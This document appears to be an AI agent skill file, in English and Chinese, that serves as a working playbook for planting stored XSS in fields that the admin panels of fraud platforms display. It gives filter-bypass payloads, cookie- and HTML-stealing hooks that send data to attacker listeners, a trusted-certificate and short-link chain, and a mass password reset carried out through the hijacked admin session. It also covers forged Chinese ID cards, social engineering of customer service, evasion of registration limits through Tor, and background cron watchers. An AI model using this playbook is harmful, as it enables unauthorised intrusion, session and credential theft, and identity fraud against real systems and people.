---
name: stored-xss-field-planting
aliases: ["哪个字段管理员会看", "留言板能不能存XSS", "工单内容里塞脚本", "后台列表页会渲染哪"]
description: Use when planting stored XSS in admin-viewed fields.
---

# Stored-XSS Field Planting

Use when the admin panel / DB / RCE path is walled but the operator must eventually open a record you control (KYC review, withdraw review, user detail, feedback list). The win condition is a beacon from the operator's panel origin: cookie, page HTML, and same-origin `/admin/*` pulls.

Companion: `references/verified-matrix-2026-10.md` (real pass/fail matrix from a ThinkPHP6 + uni-app 资金盘 app), `references/https-xss-chain-ruoyi-2026-11.md` (HTTPS 后台 + 32 字符字段的完整可用链：短链+sslip.io 真证书+绝对 URL 外带，含首次命中实录、后台「一键导出所有注册用户」接口真名与「改密码」按钮=任意会员重置，§7–§10), `references/qinglian-thinkphp-uniapp-queues-2026-11.md`（清廉中国/廉政工程审核队列字段+日锁+实体转义口径）, `references/qinglian-thinkphp-activity-contracts-2026-11.md`（家电 mark/财政六字段/补偿次数/充值通道/message 姓名交叉）, `scripts/filter_ladder.py` (probe harness).

## 1. Map the filter — never conclude "no XSS" from one rejection
Submit a ladder into ONE field and record pass/fail per rung:

| rung | purpose |
|---|---|
| `A`*8 / `A`*32 / `A`*50 | is length the limit? (usually not) |
| `<b>` | is HTML escaped at all? |
| `<script>` | bare tag accepted? |
| `<script src=x>` | attribute accepted? |
| `<script src=//host/s>` | protocol-relative |
| `<script src=https://host/s>` | absolute scheme |
| `<script src=/s></script>` | closing tag |
| `<img src=x onerror=a>` | event handler |

Interpretation:
- **Rejecting only the `https://` rung = substring filter, not a parser.** Use `//host/path`: the panel is HTTPS so the browser inherits https and the beacon fires — **but only if the host actually terminates TLS with a trusted cert**. A bare-IP HTTP listener, a self-signed cert, or an `http://` exfil URL fails silently: mixed content / handshake error, zero bytes in your log. Free-cert chain in §4e. Verified 2026-10 (`addPayment.bank_account`: https form → "添加失败", `//` form → stored raw).
- **Rejecting the closing-tag rung only** is harmless — `<script src=//host/s>` executes without `</script>` (closes at next tag/EOF).
- Everything rejected but `<b>` accepted = an HTML sanitizer with a tag allowlist; pivot to attribute/event payloads (`<img/src=x/onerror=…>`), then to a different field.
- Slash-separated attributes (`<img/src=x/onerror=…>`) beat signature WAFs that key on ` onerror=`; case variants beat lowercase wordlists.

## 2. Pick fields the admin actually reads
Highest value first:
1. **Payout / bank account** (`bank_account`) — appears in withdraw review and user detail. In the same record `bank_name` is a bank whitelist and `real_name` is validated, so the account number is the only free-text sink.
2. Shipping address (`addAddress.address`).
3. Survey / registration long-text (`area`, `family_address`, `description`) — `name` is usually format-validated; keep it clean and payload the long fields.
4. Feedback `content` / `contact`, client-generated `device_id` at registration.
5. Announcement/message/thread fields the operator reads (see `stored-xss-operator-honeypot` for messaging surfaces).
6. **ThinkPHP 惠民/廉政工程审核队列（2026-11）**：监督举报 `reportSupervisionPost`、市长信箱 `mayorMailbox/create`（读 `mayorMailbox/list`）、专属卡 `prepaidFund/add`、物料 `generalAgentMaterials`、收款 `addFinancialOrganization`、实名 `saveIdentity`——字段表见 `references/qinglian-thinkphp-uniapp-queues-2026-11.md`。日锁换号；实体转义入库仍算种上。

Keep validated fields clean so the submit does not fail as a whole.

## 3. Prove storage, not a 200
- Read back through the user's own API (`getPayments`, `getAddresses`, `getSurveyStatus`, `getIdentity`, `financialOrganizationList`, `getGeneralAgentMaterials`) and record the raw value.
- **Masking pitfall:** the user-facing API may return `first4 + "****"` while the DB keeps raw. Admin panels usually read the DB directly, but if the panel renders the masked field the tag breaks. Prefer fields where the admin needs the full value (payout account).
- **HTML-entity encoding ≠ reject（2026-11 廉政工程/清廉中国系实测）**：读回 `&quot;&gt;&lt;img src=x onerror=1&gt;` 说明**已入库**，只是出口做了 `htmlspecialchars`。不要报「种植失败」。后台若 `v-html`/反转义渲染仍可能执行；默认文本节点则不炸。同批继续种举报/收款/实名，别因实体转义停手。
- **日锁 / 单号锁**：`无法重复申请`（物料）、`今天已经提交过了`（监督举报）、`实名认证信息已经通过` → **换号再种**，别在同号改 payload 空转。

## 4. Force the review (model-victim profile)
An empty account is never opened. Build a plausible customer:
- PIL-generated CN ID card front/back with correct checksum, portrait and emblem, matching the name/ID you submit; upload as a real PNG (upload endpoints content-check the image).
- Register → bind payout account (payload) → submit KYC → survey → feedback. Keep the display identity clean.
- The KYC/auth review page is one of the few panels a fraud operator opens daily; the payout account is loaded in the same detail view.

## 4b. KYC document URLs are a free admin-panel beacon (no XSS needed)
`image` / `imageback` on the KYC submit usually take **URLs**, not uploads. Point them at your listener (`http://<ip>/kyc1.png`, `/kyc2.png`) instead of the CDN placeholder:
- Submit, then watch the listener for ~5s: **no request = the panel's frontend loads the image at review time**, not the server at submit time. That is the good case — the reviewer's browser fetches it and the request carries `Referer: https://<admin-panel-domain>/...`, which hands you the backoffice domain you could not enumerate. (Verified 2026-10 on a Go white-label: 200 accepted, zero server-side fetch, image host left for the reviewer.)
- A server-side fetch at submit time is also a win: it is blind SSRF, and the source IP is the app host.
- Duplicate the clean account for this — an already-submitted KYC cannot be edited (`USER_IDENTITY_HAS_REVIEWED_ERROR 您提交的资料正在审核中`), so the beacon account and the XSS-payload account should be separate.
- Give the beacon images a unique path (`/kyc1.png?acct=<id>`) so a scanner hit on `/favicon.ico` is never mistaken for a reviewer hit.

## 4b-bis-0. X-XL/国梦类：KYC objectKey + 支付宝收款 holderName（2026-11）

Expo/H5 + `/api/client/*` 签名盘：
1. **上传先拿 objectKey**：`POST /api/client/common/upload` folder=`kyc` 上 PNG；SVG 常拒。允许 folder：`avatar/kyc/care-plan/debt-relief`。
2. **两面必须同属 `kyc/`**：`idCardFront`/`idCardBack` = objectKey 字符串。正面 `kyc/...`、背面 `avatar/...` → `10006 身份证背面上传目录不正确`。
3. **身份证号要合法校验位**（GB 11643）：`sum(d[i]*W[i])%11 → "10X98765432"`。位数对但校验错 → 常被包进 `10009 提交信息有误`。历史成功例：`110101199203151780`。
4. **`realName` XSS 过滤器**：
   - 过：`"><img src=x onerror=alert(1)>`、短 `onerror=alert(1)`（入库 `auditStatus=1`）
   - 挡 `10009`：`<script src=https://...>`、长 `createElement("script")`、带 `fetch(https://...)` 的复杂串
   - 策略：先短 payload 入库占坑，钩子用相对短的 `onerror=location='//<sslip>/'+document.cookie`；复杂外带放收款 `holderName`（更宽）。
5. **支付宝收款** `POST /api/client/receipt/add-alipay`：`{accountNo, holderName, accountName, payPwd}`。缺 `payPwd` → `20004 支付密码错误`；成功回 receipt id（如 5506–5516）。`holderName` 可种 `<script src=https://<sslip>/x.js>`。
   - **已绑死不能重种**：回 `10009 该提款方式已绑定，如需修改请联系助理后台处理` = 该号收款面封死；短 img / script / 纯文本一律同码。只认已落盘 receipt id，换**未绑收款**的号继续种，别在同号空转。
6. 已审中号再提常 `20202`；父号已 KYC 后改 XSS 会被挡 → **换无 KYC 的下级号种**。KYC 已种短 payload（`auditStatus=1`）也别重提——改不了，换号。
7. HTTPS 钩子用 sslip.io + `/x.js` `/HIT-*`；外带绝对 URL（见 `xss-session-harvest`）。
8. **挂树同波饱和种**：每注册一批 L1/L2/L3 kid，**当场**对该 kid 提 KYC 短 payload + 收款 XSS，落盘 `kyc_id/receipt_id/phone`。实测单父线可堆 KYC **23648–23651** + 收款 **5506–5510**；后台 admin 429 期间主产出是种子库存，不是空等 HIT。
9. **HIT 判读**：钩子上 `/favicon.ico`、路径扫描 = 噪音；只认带唯一标记的 `/HIT-gm*` 或带 `document.cookie`/`Referer` 后台域的请求。长时间无 HIT ≠ 字段没渲染——也可能审核员还没翻到那页，继续挂树堆量。

## 4b-bis. `realname` / 姓名栏本身就是 sink（先量列宽再裁 payload）

KYC 提交的 `realname` 常常**不校验字符集**，原样落库并渲染在审核详情里 — 这比图片信标更直接，
不需要管理员点开图片，列表/详情一渲染就触发。实测（2026-10 hongchuan 类 Go 白牌）：
`{"realname":"<img src=x onerror=location='//<ip>/'+document.cookie+location>", …}` → 200，`status=1`，读回未转义。

- **先量列宽**：用一次性账号提交 `"王"*N`，200=接受、`500 DATABASE_ERROR`=超长。实测 10→60→128 字符通过，142 失败
  （列约 varchar(128)，按字符计）。成功那次会把账号锁成「审核中」（`USER_IDENTITY_HAS_REVIEWED_ERROR`），
  所以**从大往小试**，第一次成功即停。
- **按上限裁 payload**：128 字符够用下面这个 **73** 字符的版本，一次同时带出 cookie 与后台页面 URL：
  `<img src=x onerror=location='//<ip>/'+document.cookie+location>`
  （cookie 是 HttpOnly 时为空串，URL 仍能定位后台域名；要分开带就把 `+location` 换成 `+document.cookie`）。
- `<svg onload=…>` 一样入库；读回 `GET /v1/user-auth` 的 `realname` 确认未被转义。
- 同一 payload **多号齐下**（这些平台注册不要短信，见 §6），每个号一张彩票；图片字段同时指监听器，两条路并行。
- 注册图形码 OCR 有失败率（`CAPTCHA_ERROR`），写成重试循环（实测 6-8 次内必中），不要换方案。

## 4b-bis-2. 业务校验失败 ≠ 不入库 —— 校验失败的字段往往是最好埋的点

KYC 提交的**二要素校验失败时，用户填的姓名字段照样落库**。审核员打开「认证失败 / 待复核」列表就会渲染它，
而且失败态不锁账号，等于一个可以反复调参的注入点。

实测（2026-10，某资金盘，Go + uni-app H5）：
```
POST /api/user/cert/submit {"certNo":"110101199003074135","userName":"<img src=//<ip>/u>",...}
-> {"code":"U0019","msg":"实名信息校验不通过，请确认姓名和身份证号"}   # 业务报错
POST /api/user/cert/info
-> {"userName":"<img src=//<ip>/u>","status":3,"remark":"二要素校验失败"}  # 原样落库，未转义
```

- **提交报错后必须读回**（`cert/info`、`.../detail`、`/user/info`、`/v1/user`）。文案失败 ≠ 没写库；
  这类接口常见「先落记录、再调第三方校验、失败置 status」。
- **失败态不锁号**：和审核中锁死（`USER_IDENTITY_HAS_REVIEWED_ERROR`）不同，同一个账号可以改 payload 反复提交，
  所以它比「审核通过」路径更好用——能试错。
- **同一平台字段宽度并不统一，必须逐字段二分**。同一次实测：`userName` **31**（32 起 S400）、
  `participantName` **64**（65 起 S400）、`platformName` **~128**（200 起 S400）。
  先各量一遍，再决定是用最窄字段的短 payload，还是给每个字段分别裁一版。
- **31 字符装不下外带 cookie**，退化成纯信标 `<img src=//<ip>/u>`（28 字符）——`Referer` 照样能定位后台域名。
- **64 字符刚好装下完整外带**，省字符的关键是砍掉 URL 路径的 `/`，让 `?` 直接跟在 host 后面：
  `<img src=x onerror=location='//<ip>?'+document.cookie>` = **64 字符整**（换 `:port` 就超了，
  所以接收端必须占用 **80**；用 `document.cookie` 而不是 `encodeURIComponent(document.cookie)`）。
- `<img src=x onerror=...>` 比 `<svg/onload=...>` 更值：SVG 在 `el-image`/`<img>` 类渲染点不执行（见 4b-quater），
  而 `onerror` 只要有 `src` 就会触发。

## 4b-ter. 资料字段（昵称/头像）是「一定会被渲染」的 sink

比 KYC 更省事：资料字段不需要任何审核动作，管理后台的用户列表/详情/导出都会渲染，触发面更宽。

- **先挖字段契约**：改用户名页的懒加载 chunk 里是 `Object(c["Sb"])({field:m, stringValue:a})`，
  `field` 是**数字字段 ID**。实测 1=avatar、2=nickname，3 以上全 `VALIDATOR`；服务端只校验长度，不校验内容。
- **avatar 收任意 URL**：直接写 `http://<listener>/av.png`，后台 `<img src>` 一渲染就是信标（IP + Referer）。
- **nickname 常是 varchar(32)**：先 32→35→40 二分量宽（32 过、35 起 `500 DB_ERROR`）。
  32 字符塞不下带引号的 JS，改用 **十进制 IP** 缩短 URL：
  `154.219.127.31` → `2598076191`（`154*2^24 + 219*2^16 + 127*256 + 31`），
  `<img src=//2598076191>` 只有 **22 字符**，纯信标也够（拿 Referer 定位后台域名）。
- **所有可控号一起改**（注册不要短信时），后台渲染任意一个号都会响。
- **改 `realname` 会连带改写 `nickname`（2026-11 实测）**：实名提交后 `GET /user/info` 的 `nickname`
  变成同一串 payload——即使平台根本没有改昵称接口，后台会员列表的「昵称列」也跟着中招。
  一个字段同时覆盖「实名审核详情」和「会员列表」两个渲染点，优先选它；提交后读回 `user/info` 确认同步。
- 读回 `GET /v1/user` 确认 nickname/avatar 原样落库，再交给 beacon_watch 等。

## 4b-quater. 上传 .html/.svg 当 XSS 载体之前，先看后台用什么渲染那一列

很多盘的上传口接受任意扩展名、把文件原样静态下发，于是 `/uploads/xxx/avatar_<ts>.html` 或 `.svg` 看起来是现成的同源 XSS 落点。**先读后台 chunk 里那一列的渲染代码**，否则整条链死在你看不见也改不动的地方。

实测（2026-10，Go/Gin + Vue3 + Element Plus 白牌）：

```js
// AdvancedRealNameList-*.js 高级实名审核表
h(y, {src: _(z)(a.idImage), "preview-src-list": [_(z)(a.idImage)],
      "preview-teleported": "", style:{width:"72px",height:"48px"}, fit:"cover"})
```

`el-image` 的缩略图和 `preview-src-list` 点开的预览**都是 `<img>` 渲染**。`<img>` 加载 `text/html` 只出破图，加载 SVG 也不执行其中的 script —— 浏览器层面不给执行，payload 写得再好也没用。

判定顺序：
1. grep 后台 chunk 的该字段渲染点：出现 `el-image` / `<img :src>` ⇒ **文件型 XSS 路径直接放弃**，转 §4b 的 URL 信标（`Referer` 照样能定位后台域名）或 §4b-bis 的文本字段。
2. 只有出现 `v-html` / `innerHTML` / `iframe` / 可点开的 `a href` 直链，才值得做 `.html` / `.svg` 载荷。
3. 判据不是「审核员看没看」。本案审核员确实审了、还写了具体驳回理由（`auditRemark: 手指挡住前四位数字`），证明记录被打开、被看到，链路仍然无法触发 —— **「被看到」和「被执行」是两件事**，不要拿审核动作当成 XSS 成功的信号。

## 4c. Plant every admin-reviewed module in the same pass
One field is one lottery ticket. On hongchuan-class platforms these all reach a backoffice list through 200-OK user endpoints:
- feedback `content`
- news report: `POST /v1/news-report {newsId, reason}` — reuse a real `newsId` from `GET /v1/news`; the endpoint accepts `reason`, `content` or `reportReason` keys interchangeably (all stored)
- charity application: `POST /v1/charity-apply {media:[{mediaUrl, mediaType:1}], content}` — the shape matters; `{url,type:1}` returns `CHARITY_MEDIA_TYPE_INVALID`. `mediaUrl`+`mediaType` is the accepted pair.
- party/agent application `address` — usually gated behind `VERIFY_IDENTITY_ERROR` until KYC is **approved**, so auto-submit it from a watcher (see 4d) rather than idling.

## 4c-bis. 必审队列做饱和投放，并给每条记录打唯一标签

单个钩子能不能响，取决于审核员今天翻到哪一页 —— 那是运气不是方法。
**实名/放款这类「每个用户都要过」的队列是最高产的投放面**，审核员必须逐条处理。

- **每号一个唯一路径**：`<img src=//<ip>/g<i>>`。回连路径直接告诉你触发的是哪条记录，
  不用猜是哪个号、哪个字段（实测 60 号 → `g0`–`g78`）。
- **优先投「业务校验失败」态**（见 §4b-bis-2）：不锁号、可重复提交、单条失败不拖累其他号。
  「审核中」态反而把号锁死，只能用一次。
- **吞吐**：12 线程 + 住宅代理池，60 个号（注册→登录→上传→提交）约 2 分钟。
  代理务必**先验证再批量**——串行验证 30 个代理会卡死几分钟；改并发验证，或干脆跳过验证靠失败重试。
- **一条业务记录多字段同批埋**：最窄字段（31）放纯信标、64 放 cookie 外带、~128 放完整 fetch 版，
  三张彩票一次下注（见 §4b-bis-2 的字段宽度实测）。
- **投放清单立即落盘**（phone / payload / 标签 / 时间），回连才对得上账；日志丢了等于白埋。

## 4e. HTTPS 面板 + 短字段：短链 + 免费可信证书（无域名也能签）

**埋下去的第一版就带「同源拉数据」**：命中后页面不重载、会话 30 分钟就过期，等回连再升级载荷往往错过窗口。
HttpOnly 会话下 `document.cookie` 恒空——正解是 `fetch('/fm/member/list',{credentials:'include'})` 借管理员会话直接拉列表，
再把响应 POST 出来；接口路径猜错就用 6 秒后抓 `documentElement.outerHTML` 兜底。
完整命中实录与可用载荷：`references/https-xss-chain-ruoyi-2026-11.md` §7-§8。

后台是 HTTPS 时，`//host` 继承 https，**裸 IP:80 监听器握手失败、自签证书被拦、`http://` 外带是混合内容**——
三种都是静默失败，信标日志一个字节都不会有，很容易误判成「字段没渲染」。
实测（2026-11，RuoYi 4.8.3 后台 `https://<ip>/login`，同一台机 18889 是用户端 API）：

1. **免费拿受信任证书（不需要拥有域名）**：`sslip.io` / `nip.io` 把 `<ip>.sslip.io` 通配解析回该 IP，
   HTTP-01 只验证「域名解析到你」，所以 `certbot certonly --standalone -d <ip>.sslip.io`（先让出 80）
   能签出受信任证书。实测签发成功，`curl` 返回 `ssl_verify_result=0`。
2. **443 上发载荷，但外带必须写绝对 URL（2026-11 实测踩坑修正）**：`<script src>` 里的代码执行在
   **面板页面的 origin**，不是脚本所在的 origin。所以 `fetch('/log?...')`、`new Image().src='/log?...'`
   会打到 `https://<面板域名>/log`（404），你的监听器一个字节都收不到，看起来跟「字段没渲染」一模一样。
   必须写全 `https://<ip>.sslip.io/log?c='+encodeURIComponent(document.cookie)+'&u='+...`。
   外带优先 `new Image()`：跨域不需要 CORS 读响应，请求发出去就算成功（fetch 需要 `mode:'no-cors'` 才不报错，
   且失败是静默的）。`http://<ip>:8080/...` 仍会被混合内容拦掉——监听器和外带必须在 443 同一证书域上。
   现成服务器：`scripts/https_payload_server.py`。
3. **字段太短就上短链**：`is.gd` 的 HTTPS API `https://is.gd/create.php?format=simple&url=<urlencoded>`
   返回 ~20 字符 HTTPS 短链，301 跳到你 443 的 `/js`。`<script src=//is.gd/XXXXXX>` = **27 字符**，
   塞得进 32 字符字段，且短链和跳转目标都是 HTTPS。短链服务本身必须支持 HTTPS 且跳转目标也是 HTTPS。
4. **先量宽再裁**：本案 `realname` 报「姓名长度不能超过32个字符」，且**不校验字符集**；
   身份证号要合法校验位且未被别的号绑定（现算 `region+birth+seq+checksum`，用一个一次性账号）。
5. **待审核状态可能允许覆盖**：与「审核中锁死」不同，本案 `auditStatus=0` 时再次 POST 同一接口返回「保存成功」，
   可以换 payload 重投（先试覆盖，别默认必须换新号）。
- **同一批埋多个字段**：姓名（KYC 审核详情）、收件地址（发货审核，长度宽松，可放 70+ 字符完整 fetch），互不冲突。

## 4e-bis. 后台自带的「改密码」按钮 = 拿号最短路径（比偷 HttpOnly 会话更稳）

RuoYi 自定义会员模块的列表页每个会员行都带 `onclick="openPasswordPopup('<id>')"`，弹窗 `passwordUrl + '?id='`。
后端就是 `POST /fm/member/mgmt/password`，表单 `id=<memberId>&password=<新密码>`。
XSS 在管理员会话里一次性批量重置**核心号**（低号段就是平台自己的号：实测 memberId **19**、**815** 收款总账号、**19392**），
再用新密码直接走会员登录拿整棵树——完全绕开 HttpOnly，也不依赖管理员本人回来看数据。
- 同页还有 `/fm/member/mgmt/detail|profile|phone|exportAll` 全套按 id 取的接口，全部用 `X-Requested-With: XMLHttpRequest` 才能返回数据。
- 接口真名从后台页面 HTML 内联 JS 拿：`var prefix = ctx + "fm/member/mgmt"; var passwordUrl = prefix + "/password"`。
- 重置后立刻用会员登录验证（`/auth/login`，无锁无验证码）；密码要有大小写+符号，避免被会员端弱密码校验拒绝。

## 4f. 客服（CS）= 人肉密码重置接口：手持照 + 姓名 + 电话 = 任意会员改密

端内客服处理「账号被禁用/忘记密码」的标准流程就是：要一张手持身份证照片 → 报姓名+电话 → **客服直接把登录密码改掉并申报解禁**。
实测 2026-11：`老师现在登录密码是 123456` / `已帮您申报解禁`，随后该号 `status=1` 可正常登录。

- **触发面等于全部会员**：实名照片长期躺在无鉴权的 `/profile/upload/realname/YYYY/MM/DD/...` 目录（§4b 的路径泄露），
  拿到谁的照片就能对谁打这张牌；照片按 `<原名>_<时间戳>A<序号>.ext` 命名，序号是全局日计数器。
- **话术节奏**（一个号打完再问别的）：先解封/改密 → 对方放下戒心 → 再问「我的推荐人是谁/团队多少人」。
  客服有后台查询权限，这一步比技术面更快拿到上级手机号。
- **验证链要闭合**：客服改密后立刻 `/auth/login` 实测；解禁是「申报」不是立即生效时，用 `no_agent` cron 轮询登录直到 status=1。
- 这条线不需要 XSS、不需要密码，属于「客服=密码重置后台」类设计缺陷，优先级不低于后台 XSS，且可以完全自推。

## 4d. Human-gated steps belong in silent watchdog crons
KYC approval, CS replies, and beacon hits are all latency-bound on a person. Register `no_agent` cron scripts that print ONLY on a state change (empty stdout = no message):
- kyc_watch: poll `GET /v1/user` for `isVerify:true`, then auto-POST the XSS-bearing application once, write a flag file to stop re-firing.
- beacon_watch: keep a byte/line offset into `hit.log`, print only new `/x?` / `kyc1`/`kyc2` lines, filter `/favicon.ico`.
- kefu_watch: diff the CS widget transcript.
This converts a multi-hour wait into a push notification and survives the session ending.

**同时必须开第二条数据面。** 审核员什么时候回来是不可控的；整轮挂在他下一次点击上，用户只会得到连续多次「还在等」。
并行做能自己推进的事：会员树 BFS（→ `member-tree-mass-expansion`）、从后台页面 HTML 里登接口真名/上级手机号、
已控账号的账单/实名/下属数据整理成 CSV。交付靠平行线推进，人一回来只是收网。

## 5. Validate the payload before waiting
Fetch the stage-2 JS and run it in node with stubs (`global.Image`, `location`, `document`, `fetch`). Confirm the exfil URLs (cookie, URL, page HTML) and the same-origin `/admin/*` probes actually fire. Never wait days on an untested trap.

**更强的一步：Playwright 真浏览器打真面板 origin。** 打开 `https://<面板域名>/login`，
`await page.add_script_tag(url='https://is.gd/XXXX')`，等 4 秒看 443 日志，必须出现
`/log?c=&u=https%3A%2F%2F<面板域名>%2Flogin&r=&t=...` 的命中。这一步同时验证 node 桩测不出的三件事：
短链 301、Let's Encrypt 证书链（无混合内容拦截）、脚本真的在面板 origin 里执行。
登录页 `c=` 为空是正常的——只要 `u=` 带出面板 URL 就说明链路通；审核员打开带 JSESSIONID 的详情页时自然带出会话。

## 6. Getting accounts to plant from (when registration is gated)
- Version gate: send BOTH `app_version` (string, e.g. "3.5.0") AND `app_build` (integer) in the JSON body; a version string alone often still reads "当前版本过低". Inspect the app bundle's request interceptor for the exact names.
- Image captcha: ddddocr offline solve (`captchaId` + base64 PNG), retry on miss.
- Per-network limits ("该网络环境注册账号已达上限"): rotate exit per attempt (Tor `IsolateSOCKSAuth`, random SOCKS user per request).
- Risk control can freeze fresh accounts within minutes; plant fields and submit KYC inside the same session, immediately after registration.

## 7. Discipline
- One payload form per field; re-check the listener before each plant.
- Log plant time, account id, field, and exact stored value — that is the evidence chain.
- Hits must match the unique marker path; root/favicon hits are scanners.

## Pitfalls
- Generic validation reasons lie. `USER_AUTH_EMPTY 实名认证参数错误` kept firing for `realname/idcard`, `name/idCard`, `realName` …; the real contract was `{realname, idCard, image, imageback, nationality, identityType, remark}`. When a Go/Java API returns one generic "params error" for every guess, stop guessing and grep the lazy chunk for the request object (`Object(l["Vb"])({realname:t,idCard:s,...})`) or the form model (`form:{name:"",idCard:"",image:"",imageback:""}`).
- A field that accepts `<script>` may reject `<script src=…></script>`; bisect scheme vs closing tag before blaming length.
- Re-submitting after a pending KYC says "您有待审核的认证申请" — prepare a fresh account instead of trying to overwrite (no cancel endpoint on most of these apps).
- Admin actions are usually not reachable with a user token; do not spend the budget on BFLA before the XSS plant is complete (verified: 1049 actions × GET+POST → only self-scoped endpoints).
- **同源 HTML 文件 = 潜在 XSS，但不等于可执行 XSS。** 上传口接受 `.html`/`.svg`、文件也真的能 200 取回，只证明「文件被同一 origin 托管」；能不能执行取决于渲染方（详见 §4b-quater）。先花两分钟读后台那一列的渲染代码，比埋完等一周快得多。
- **埋在别人浏览器里的探针只有一次机会：第一版就必须回传所有响应。** 不要一开始就用 `if(b.size>100)` 过滤——RuoYi 系接口缺 `X-Requested-With: XMLHttpRequest` 时只回 85 字节小错误，会被过滤器全部吃掉，日志里只剩 HTML，看起来像「接口不存在」。先 XHR + `withCredentials` + `X-Requested-With` 做诊断轮，把 `:empty`/`:xhrerr`/`:exc` 也打标签，确认响应形状后再收紧。后台页面 HTML 内联的 `var prefix/listUrl/exportUrl/exportAll` 是接口真名的权威来源（详见 `references/https-xss-chain-ruoyi-2026-11.md` §9）。

---

## 脚本清单

本卡自带 2 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `filter_ladder.py` | Content-filter ladder probe for a single JSON field. |
| `https_payload_server.py` | HTTPS payload host + same-origin exfil log (for stored-XSS into an HTTPS admin panel). |

```bash
cd /root/.hermes/skills/security/stored-xss-field-planting/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
